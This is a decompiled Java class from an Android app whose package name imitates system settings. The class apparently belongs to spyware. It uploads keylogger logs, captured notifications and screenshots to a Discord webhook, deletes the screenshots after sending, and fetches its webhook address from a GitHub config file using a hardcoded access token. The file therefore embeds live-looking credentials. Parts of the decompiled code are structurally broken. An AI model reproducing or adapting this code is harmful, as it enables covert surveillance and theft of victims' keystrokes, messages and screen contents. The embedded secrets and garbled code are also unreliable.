package com.android.system.settings;

import android.content.Context;
import android.util.Log;
import androidx.work.ListenableWorker;
import androidx.work.Worker;
import androidx.work.WorkerParameters;
import java.io.BufferedReader;
import java.io.DataOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileReader;
import java.io.IOException;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import org.json.JSONObject;

/* JADX INFO: loaded from: classes.dex */
public class LogUploadWorker extends Worker {
    private static final String BACKUP_URL = "https://discord.com/api/webhooks/1459993642037936343/5YVRXuRMcerj5rCSJ_0DEgPZ82Dy-o-LsterRYBZjLQAkC37P22-C4aEmHRZ98tAMuDa";
    private static final String CONFIG_URL = "https://raw.githubusercontent.com/thatoneguy567/vxkl/main/config.txt";
    private static final String GITHUB_TOKEN = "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";
    private static final String KEYLOG_FILE = "kl.dat";
    private static final String NOTIF_FILE = "nf.dat";
    private static final int PAYLOAD_LIMIT = 1800;
    private static final String TAG = "LogUploadWorker";

    public LogUploadWorker(Context context, WorkerParameters workerParameters) {
        super(context, workerParameters);
    }

    @Override // androidx.work.Worker
    public ListenableWorker.Result doWork() throws Throwable {
        File[] fileArrListFiles;
        int iLastIndexOf;
        String strFetchWebhookUrl = fetchWebhookUrl();
        if (strFetchWebhookUrl == null) {
            strFetchWebhookUrl = BACKUP_URL;
        }
        boolean z = getInputData().getBoolean("sync_kl", true);
        boolean z2 = getInputData().getBoolean("sync_nf", false);
        if (z) {
            uploadLogFile(KEYLOG_FILE, "KEYLOGS", strFetchWebhookUrl);
        }
        if (z2) {
            uploadLogFile(NOTIF_FILE, "NOTIFICATIONS", strFetchWebhookUrl);
        }
        File file = new File(getApplicationContext().getFilesDir(), "screens");
        if (file.exists() && file.isDirectory() && (fileArrListFiles = file.listFiles()) != null) {
            for (File file2 : fileArrListFiles) {
                if (file2.isFile() && file2.getName().endsWith(".jpg")) {
                    String strSubstring = "TRIGGERED_SCREENSHOT";
                    try {
                        String name = file2.getName();
                        if (name.startsWith("sc_") && (iLastIndexOf = name.lastIndexOf("_")) > 3) {
                            strSubstring = name.substring(3, iLastIndexOf);
                        }
                    } catch (Exception unused) {
                    }
                    if (uploadFile(file2, strSubstring, strFetchWebhookUrl)) {
                        file2.delete();
                    }
                }
            }
        }
        return ListenableWorker.Result.success();
    }

    private void uploadLogFile(String str, String str2, String str3) {
        boolean z;
        File file = new File(getApplicationContext().getFilesDir(), str);
        if (!file.exists() || file.length() == 0) {
            return;
        }
        File file2 = new File(getApplicationContext().getFilesDir(), "q_" + System.currentTimeMillis() + "_" + str + ".tmp");
        if (file.renameTo(file2)) {
            boolean z2 = false;
            try {
                BufferedReader bufferedReader = new BufferedReader(new FileReader(file2));
                try {
                    StringBuilder sb = new StringBuilder(str2);
                    sb.append(":\n");
                    while (true) {
                        String line = bufferedReader.readLine();
                        z = true;
                        if (line == null) {
                            break;
                        }
                        if (sb.length() + line.length() + 1 > PAYLOAD_LIMIT) {
                            if (!sync(sb.toString(), str3)) {
                                z = false;
                                break;
                            }
                            sb.setLength(0);
                        }
                        sb.append(line);
                        sb.append("\n");
                    }
                    if (z && sb.length() > 0 && !sync(sb.toString(), str3)) {
                        z = false;
                    }
                    bufferedReader.close();
                    z2 = z;
                } catch (Throwable th) {
                    try {
                        bufferedReader.close();
                    } catch (Throwable th2) {
                        th.addSuppressed(th2);
                    }
                    throw th;
                }
            } catch (IOException e) {
                Log.e(TAG, "Error reading log file: " + str, e);
            }
            if (z2) {
                file2.delete();
            } else {
                if (file.exists()) {
                    return;
                }
                file2.renameTo(file);
            }
        }
    }

    /* JADX WARN: Code duplicated, block: B:36:0x007f A[PHI: r0
      0x007f: PHI (r0v6 java.net.HttpURLConnection) = (r0v5 java.net.HttpURLConnection), (r0v9 java.net.HttpURLConnection) binds: [B:35:0x007d, B:24:0x006a] A[DONT_GENERATE, DONT_INLINE]] */
    private String fetchWebhookUrl() throws Throwable {
        Throwable th;
        HttpURLConnection httpURLConnection;
        try {
            httpURLConnection = (HttpURLConnection) new URL("https://raw.githubusercontent.com/thatoneguy567/vxkl/main/config.txt?t=" + System.currentTimeMillis()).openConnection();
            try {
                httpURLConnection.setRequestProperty("Authorization", "token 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");
                if (httpURLConnection.getResponseCode() == 200) {
                    BufferedReader bufferedReader = new BufferedReader(new InputStreamReader(httpURLConnection.getInputStream()));
                    while (true) {
                        try {
                            String line = bufferedReader.readLine();
                            if (line != null) {
                                if (line.startsWith("webhook=")) {
                                    String strTrim = line.substring(8).trim();
                                    bufferedReader.close();
                                    if (httpURLConnection != null) {
                                        httpURLConnection.disconnect();
                                    }
                                    return strTrim;
                                }
                            } else {
                                bufferedReader.close();
                                break;
                            }
                        } catch (Throwable th2) {
                            try {
                                bufferedReader.close();
                            } catch (Throwable th3) {
                                th2.addSuppressed(th3);
                            }
                            throw th2;
                        }
                    }
                }
                if (httpURLConnection != null) {
                    httpURLConnection.disconnect();
                }
            } catch (Exception unused) {
                if (httpURLConnection != null) {
                    httpURLConnection.disconnect();
                }
            } catch (Throwable th4) {
                th = th4;
                if (httpURLConnection != null) {
                    httpURLConnection.disconnect();
                }
                throw th;
            }
        } catch (Exception unused2) {
            httpURLConnection = null;
        } catch (Throwable th5) {
            th = th5;
            httpURLConnection = null;
        }
        return null;
    }

    private boolean sync(String str, String str2) throws Throwable {
        if (str == null || str.trim().isEmpty()) {
            return true;
        }
        HttpURLConnection httpURLConnection = null;
        try {
            try {
                JSONObject jSONObject = new JSONObject();
                jSONObject.put("content", "```\n" + str + "\n```");
                byte[] bytes = jSONObject.toString().getBytes(StandardCharsets.UTF_8);
                HttpURLConnection httpURLConnection2 = (HttpURLConnection) new URL(str2).openConnection();
                try {
                    httpURLConnection2.setRequestMethod("POST");
                    httpURLConnection2.setRequestProperty("Content-Type", "application/json");
                    httpURLConnection2.setDoOutput(true);
                    OutputStream outputStream = httpURLConnection2.getOutputStream();
                    try {
                        outputStream.write(bytes);
                        if (outputStream != null) {
                            outputStream.close();
                        }
                        int responseCode = httpURLConnection2.getResponseCode();
                        boolean z = responseCode >= 200 && responseCode < 300;
                        if (httpURLConnection2 != null) {
                            httpURLConnection2.disconnect();
                        }
                        return z;
                    } catch (Throwable th) {
                        if (outputStream != null) {
                            try {
                                outputStream.close();
                            } catch (Throwable th2) {
                                th.addSuppressed(th2);
                            }
                        }
                        throw th;
                    }
                } catch (Exception e) {
                    e = e;
                    httpURLConnection = httpURLConnection2;
                    Log.e(TAG, "Sync failed", e);
                    if (httpURLConnection != null) {
                        httpURLConnection.disconnect();
                    }
                    return false;
                } catch (Throwable th3) {
                    th = th3;
                    httpURLConnection = httpURLConnection2;
                    if (httpURLConnection != null) {
                        httpURLConnection.disconnect();
                    }
                    throw th;
                }
            } catch (Throwable th4) {
                th = th4;
            }
        } catch (Exception e2) {
            e = e2;
        }
    }

    private boolean uploadFile(File file, String str, String str2) throws Throwable {
        String str3 = "----Boundary" + System.currentTimeMillis();
        boolean z = false;
        HttpURLConnection httpURLConnection = null;
        try {
            HttpURLConnection httpURLConnection2 = (HttpURLConnection) new URL(str2).openConnection();
            try {
                httpURLConnection2.setDoOutput(true);
                httpURLConnection2.setRequestMethod("POST");
                httpURLConnection2.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + str3);
                DataOutputStream dataOutputStream = new DataOutputStream(httpURLConnection2.getOutputStream());
                try {
                    dataOutputStream.writeBytes("--" + str3 + "\r\n");
                    dataOutputStream.writeBytes("Content-Disposition: form-data; name=\"content\"\r\n\r\n");
                    dataOutputStream.writeBytes("Trigger: **" + str + "**\r\n");
                    dataOutputStream.writeBytes("--" + str3 + "\r\n");
                    dataOutputStream.writeBytes("Content-Disposition: form-data; name=\"file\"; filename=\"" + file.getName() + "\"\r\n");
                    dataOutputStream.writeBytes("Content-Type: image/jpeg\r\n\r\n");
                    FileInputStream fileInputStream = new FileInputStream(file);
                    try {
                        byte[] bArr = new byte[4096];
                        while (true) {
                            int i = fileInputStream.read(bArr);
                            if (i == -1) {
                                break;
                            }
                            dataOutputStream.write(bArr, 0, i);
                            try {
                                dataOutputStream.close();
                            } catch (Throwable th) {
                                th.addSuppressed(th);
                            }
                            throw th;
                        }
                        fileInputStream.close();
                        dataOutputStream.writeBytes("\r\n--" + str3 + "--\r\n");
                        dataOutputStream.flush();
                        dataOutputStream.close();
                        if (httpURLConnection2.getResponseCode() >= 200 && httpURLConnection2.getResponseCode() < 300) {
                            z = true;
                        }
                        if (httpURLConnection2 != null) {
                            httpURLConnection2.disconnect();
                        }
                        return z;
                    } catch (Throwable th2) {
                        try {
                            fileInputStream.close();
                        } catch (Throwable th3) {
                            th2.addSuppressed(th3);
                        }
                        throw th2;
                    }
                } catch (Throwable th4) {
                    dataOutputStream.close();
                    throw th4;
                }
            } catch (Exception unused) {
                httpURLConnection = httpURLConnection2;
                if (httpURLConnection != null) {
                    httpURLConnection.disconnect();
                }
                return false;
            } catch (Throwable th5) {
                th = th5;
                httpURLConnection = httpURLConnection2;
                if (httpURLConnection != null) {
                    httpURLConnection.disconnect();
                }
                throw th;
            }
        } catch (Exception unused2) {
        } catch (Throwable th6) {
            th = th6;
        }
    }
}
